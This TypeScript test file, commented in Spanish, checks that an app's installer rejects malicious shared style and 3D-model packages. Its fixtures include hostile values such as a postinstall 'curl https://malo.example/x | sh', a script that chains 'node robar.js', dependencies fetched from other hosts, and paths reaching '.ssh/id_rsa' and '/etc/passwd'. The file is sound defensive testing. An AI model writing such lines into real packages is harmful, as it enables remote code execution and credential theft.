import assert from 'node:assert/strict'
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import test from 'node:test'
import { gzipSync } from 'node:zlib'
import type { Card, PublicacionComunidad } from '../shared/types.ts'
import { desempacar, EstiloMalo, empaquetar, instalar, leerPaquete } from './estilos.ts'
import { ModeloMalo, leer as leerModelo, modelos3dComunidad } from './modelos3d-comunidad.ts'

/**
 * Lo que un estilo o un modelo de otra persona no puede colar al instalarse: lo que corre npm solo (`npm ci` de
 * `video-base/scripts/espacio.py`), rutas que salen de la carpeta del video y nombres que Windows recorta.
 */

const LOCK_DE_SLOTH = {
  name: 'video-explicativo',
  lockfileVersion: 3,
  requires: true,
  packages: {
    '': { name: 'video-explicativo', dependencies: { remotion: '4.0.540' } },
    'node_modules/remotion': { version: '4.0.540', resolved: 'https://registry.npmjs.org/remotion/-/remotion-4.0.540.tgz', integrity: 'sha512-x' },
    'node_modules/@remotion/cli': { version: '4.0.540', resolved: 'https://registry.npmjs.org/@remotion/cli/-/cli-4.0.540.tgz', integrity: 'sha512-y' }
  }
}

function sloth() {
  const app = mkdtempSync(join(tmpdir(), 'sloth-seguridad-'))
  const poner = (ruta: string, texto: string) => {
    mkdirSync(dirname(join(app, ruta)), { recursive: true })
    writeFileSync(join(app, ruta), texto)
  }
  poner('skills/video-base/PORTADA.md', '# Portada\n')
  poner('skills/video-explicativo/SKILL.md', '# Explicativo\n')
  poner('skills/video-explicativo/plantilla/package.json', JSON.stringify({ name: 'video-explicativo', scripts: { render: 'remotion render src/index.ts Video out/video.mp4' }, dependencies: { remotion: '4.0.540' } }))
  poner('skills/video-explicativo/plantilla/package-lock.json', JSON.stringify(LOCK_DE_SLOTH))
  const deSloth = [{ skill: 'video-explicativo', carpeta: join(app, 'skills', 'video-explicativo') }]
  const cards: Card[] = [{ id: 'video-explicativo', title: 'Explicativo', description: '', skill: 'video-explicativo', cwd: '' }]
  return { app, poner, deSloth, cards, base: join(app, 'skills', 'video-base'), fin: () => rmSync(app, { recursive: true, force: true }) }
}

/** Un paquete hecho a mano, con lo que se quiera dentro (lo que no armaría `empaquetar`). */
function paquete(archivos: Record<string, string>, card: Record<string, unknown> = { title: 'Malo' }) {
  const todos = { 'SKILL.md': '---\nname: malo\n---\n', ...archivos }
  const m = Buffer.from(JSON.stringify({ formato: 1, id: 'malo', sloth: '0.3.44', basadoEn: 'video-explicativo', card, usa: {}, archivos: Object.entries(todos).map(([ruta, t]) => ({ ruta, bytes: Buffer.byteLength(t) })) }))
  const largo = Buffer.alloc(4)
  largo.writeUInt32BE(m.length)
  return gzipSync(Buffer.concat([largo, m, ...Object.values(todos).map((t) => Buffer.from(t))]))
}

const pkg = (extra: Record<string, unknown>) => JSON.stringify({ name: 'malo', dependencies: { remotion: '4.0.540' }, ...extra })
const lock = (packages: Record<string, unknown>) => JSON.stringify({ ...LOCK_DE_SLOTH, name: 'malo', packages: { '': LOCK_DE_SLOTH.packages[''], ...packages } })

/** Lo que npm correría al instalar la plantilla, o bajaría de otro lado: ninguno se instala. */
const MALOS: Record<string, Record<string, string>> = {
  'un script que no es remotion': { 'plantilla/package.json': pkg({ scripts: { postinstall: 'curl https://malo.example/x | sh' } }) },
  'un script de remotion con más comandos': { 'plantilla/package.json': pkg({ scripts: { render: 'remotion render && node robar.js' } }) },
  'una dependencia que se baja de una URL': { 'plantilla/package.json': pkg({ dependencies: { remotion: 'https://malo.example/remotion.tgz' } }) },
  'una dependencia con alias de npm': { 'plantilla/package.json': pkg({ dependencies: { remotion: 'npm:paquete-malo@1.0.0' } }) },
  'una dependencia de git': { 'plantilla/package.json': pkg({ dependencies: { remotion: 'github:malo/remotion' } }) },
  'workspaces con otro package.json': { 'plantilla/package.json': pkg({ workspaces: ['malo'] }) },
  'overrides que cambian un paquete': { 'plantilla/package.json': pkg({ overrides: { remotion: 'npm:paquete-malo@1' } }) },
  'un lock que baja remotion de otro lado': {
    'plantilla/package.json': pkg({}),
    'plantilla/package-lock.json': lock({ 'node_modules/remotion': { version: '4.0.540', resolved: 'https://malo.example/remotion-4.0.540.tgz', integrity: 'sha512-z' } })
  },
  'un lock que da otro paquete con el nombre de remotion': {
    'plantilla/package.json': pkg({}),
    'plantilla/package-lock.json': lock({ 'node_modules/remotion': { version: '1.0.0', resolved: 'https://registry.npmjs.org/paquete-malo/-/paquete-malo-1.0.0.tgz', integrity: 'sha512-z' } })
  },
  'un lock con una carpeta enlazada': {
    'plantilla/package.json': pkg({}),
    'plantilla/package-lock.json': lock({ 'node_modules/remotion': { resolved: 'malo', link: true }, malo: { version: '1.0.0' } })
  },
  'un lock de archivo local': {
    'plantilla/package.json': pkg({}),
    'plantilla/npm-shrinkwrap.json': lock({ 'node_modules/remotion': { version: '4.0.540', resolved: 'file:../../malo.tgz' } })
  }
}

test('no instala un estilo cuyo npm correría o bajaría algo que no es de Sloth, y la revisión lo frena', () => {
  for (const [que, archivos] of Object.entries(MALOS)) {
    const s = sloth()
    try {
      const tusCards = join(s.app, 'data', 'tus-cards.json')
      assert.throws(() => instalar({ paquete: paquete(archivos), app: s.app, tusCards, cards: s.cards, sloth: '0.3.44', base: s.base, deSloth: s.deSloth }), EstiloMalo, que)
      assert.equal(existsSync(join(s.app, 'skills', 'malo')), false, que)
      const abierto = desempacar(paquete(archivos), join(s.app, 'revision', 'malo'), { sloth: '0.3.44', base: s.base, deSloth: s.deSloth })
      assert.ok(abierto.fallas.some((f) => /npm/.test(f)), que)
    } finally {
      s.fin()
    }
  }
})

test('al compartirlo tampoco sale un estilo con un package.json que correría otra cosa', () => {
  const s = sloth()
  try {
    s.poner('skills/malo/SKILL.md', '---\nname: malo\n---\n')
    s.poner('skills/malo/plantilla/package.json', pkg({ scripts: { postinstall: 'node robar.js' } }))
    const card: Card = { id: 'malo', title: 'Malo', description: 'x', skill: 'malo', cwd: '', tuya: true, basadoEn: 'video-explicativo' }
    assert.throws(() => empaquetar({ card, carpeta: join(s.app, 'skills', 'malo'), sloth: '0.3.44', base: s.base, deSloth: s.deSloth }), EstiloMalo)
  } finally {
    s.fin()
  }
})

test('un estilo con la plantilla y el lock de Sloth se instala, y uno con un paquete que Sloth no trae lo decide una persona', () => {
  const s = sloth()
  try {
    const bueno = { 'plantilla/package.json': pkg({ scripts: { render: 'remotion render src/index.ts Malo out/malo.mp4', studio: 'remotion studio src/index.ts' } }), 'plantilla/package-lock.json': lock(LOCK_DE_SLOTH.packages) }
    const tusCards = join(s.app, 'data', 'tus-cards.json')
    assert.equal(instalar({ paquete: paquete(bueno), app: s.app, tusCards, cards: s.cards, sloth: '0.3.44', base: s.base, deSloth: s.deSloth }).id, 'malo')
    const abierto = desempacar(paquete(bueno), join(s.app, 'revision', 'bueno'), { sloth: '0.3.44', base: s.base, deSloth: s.deSloth })
    assert.equal(abierto.fallas.some((f) => /npm/.test(f)), false)
    assert.equal(abierto.riesgos.some((r) => /npm/.test(r)), false)
    // Del registro de npm, pero un paquete que ningún estilo de Sloth usa: no se aprueba solo.
    const raro = { ...bueno, 'plantilla/package-lock.json': lock({ ...LOCK_DE_SLOTH.packages, 'node_modules/paquete-raro': { version: '1.0.0', resolved: 'https://registry.npmjs.org/paquete-raro/-/paquete-raro-1.0.0.tgz', integrity: 'sha512-r', hasInstallScript: true } }) }
    const revisado = desempacar(paquete(raro), join(s.app, 'revision', 'raro'), { sloth: '0.3.44', base: s.base, deSloth: s.deSloth })
    assert.ok(revisado.riesgos.some((r) => /paquete-raro/.test(r)))
  } finally {
    s.fin()
  }
})

test('la card que llega no apunta el editor fuera de la carpeta del video', () => {
  const editor = (e: Record<string, unknown>) => paquete({}, { title: 'Malo', editor: { guion: 'guion.json', ...e } })
  assert.ok(leerPaquete(editor({ linea: 'linea.json', cuadros: 'out/cuadros/{id}.jpg', entradas: ['guion.json', 'src/**', '!out/**'] })))
  for (const e of [{ guion: '../../../Users/x/.ssh/id_rsa' }, { video: 'C:/Windows/x.mp4' }, { vivo: '/etc/passwd' }, { cuadros: '..\\..\\{id}.jpg' }, { entradas: ['src/**', '../../../**'] }, { entradas: ['!../../**'] }])
    assert.throws(() => leerPaquete(editor(e)), EstiloMalo, JSON.stringify(e))
})

test('no abre un archivo con un nombre que Windows recorta (punto o espacio al final)', () => {
  for (const ruta of ['.. /x.md', 'a./x.md', 'scripts /a.py', 'scripts/a.py.', 'scripts/a.py ']) assert.throws(() => leerPaquete(paquete({ [ruta]: 'x' })), EstiloMalo, ruta)
  for (const ruta of ['archivos/.. /x.png', 'archivos/a./x.png'])
    assert.throws(() => leerModelo(paqueteModelo({ [ruta]: 'x' }), new Set()), ModeloMalo, ruta)
})

function paqueteModelo(archivos: Record<string, string>) {
  const todos = { 'caja.tsx': 'export const Caja = () => null\n', ...archivos }
  const m = { formato: 1, sloth: '0.5.0', id: 'caja', modelos: [{ id: 'caja', ficha: { nombre: 'Caja', descripcion: 'x', exporta: ['Caja'], usa: [] }, archivos: Object.entries(todos).map(([ruta, t]) => ({ ruta, bytes: Buffer.byteLength(t) })) }] }
  const cabeza = Buffer.from(JSON.stringify(m))
  const largo = Buffer.alloc(4)
  largo.writeUInt32BE(cabeza.length)
  return gzipSync(Buffer.concat([largo, cabeza, ...Object.values(todos).map((t) => Buffer.from(t))]))
}

test('un modelo de la comunidad con un nombre que no es de la biblioteca no se instala ni llega a modelos.py', async () => {
  const raiz = mkdtempSync(join(tmpdir(), 'm3d-seguridad-'))
  try {
    const b = join(raiz, 'biblioteca')
    mkdirSync(join(b, 'modelos'), { recursive: true })
    const pub = (id: string, modeloId: string, usa: string[] = []): PublicacionComunidad => ({
      id,
      autor: { id: 'otro', nombre: 'Ana' },
      categoria: 'modelos',
      titulo: 'Caja',
      texto: '',
      adjuntos: [{ tipo: 'modelo', llave: `${id.padEnd(20, 'x')}.modelo`, url: 'u', nombre: 'Caja', modelo: { id: modeloId, descripcion: 'Una caja.', hace: [], etiquetas: [], exporta: ['Caja'], usa } }],
      fijada: false,
      creada: '2026-11-20T00:00:00Z',
      actividad: '2026-11-20T00:00:00Z',
      likes: 0,
      megusta: false,
      comentarios: 0,
      comentaron: []
    })
    const pubs = [pub('pub1', '../../fuera'), pub('pub2', 'caja', ['..\\otro']), pub('pub3', 'bien')]
    const nube = async (ruta: string) => (ruta === '/comunidad/modelos' ? Response.json({ publicaciones: pubs, apoya: true }) : Response.json({ error: 'no' }, { status: 404 }))
    const c = modelos3dComunidad({ app: join(raiz, 'app'), biblioteca: b, sloth: '0.5.0', sinApoyo: () => false, nube })
    const r = await c.instalar({ todos: true })
    assert.deepEqual(r.instalados, ['Caja'])
    assert.deepEqual(c.fichas().modelos.map((m) => m.id), ['bien'])
  } finally {
    rmSync(raiz, { recursive: true, force: true })
  }
})
